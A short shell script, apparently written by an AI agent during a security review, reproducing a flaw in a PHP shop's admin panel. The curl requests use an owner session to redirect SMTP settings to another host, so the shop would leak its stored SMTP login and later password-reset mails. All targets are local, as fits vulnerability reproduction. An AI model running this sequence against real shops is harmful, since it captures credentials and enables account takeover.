#!/bin/sh
# Repro: a signed-in owner session (no current password) points SMTP at another host; the shop then sends
# config.php's SMTP login (and every later password-reset mail) there.
W=/tmp/claude-0/-home-user-BareBonesEshop/0d748840-4251-5787-841e-a11f82aad9b2/scratchpad/r72/secA; J=$W/out/owner.jar; P=18500
T=$($W/scripts/csrf.sh $J mail)
curl -s -b $J -c $J -o /dev/null -w "mail:save %{http_code} -> %{redirect_url}\n" --data-urlencode "csrf_token=$T" \
  --data-urlencode mode=smtp --data-urlencode host=127.0.0.1 --data-urlencode port=18525 --data-urlencode encryption=tls \
  --data-urlencode username= --data-urlencode password= --data-urlencode from=shop@myshop-r72.sk "http://127.0.0.1:$P/admin.php?p=mail&action=save"
T=$($W/scripts/csrf.sh $J mail)
curl -s -b $J -c $J -o /dev/null -w "mail:test %{http_code}\n" --data-urlencode "csrf_token=$T" --data-urlencode to=someone@myshop-r72.sk "http://127.0.0.1:$P/admin.php?p=mail&action=test"
curl -s -b $J "http://127.0.0.1:$P/admin.php?p=mail" | grep -o 'class="flash[^"]*">[^<]*' | head -3
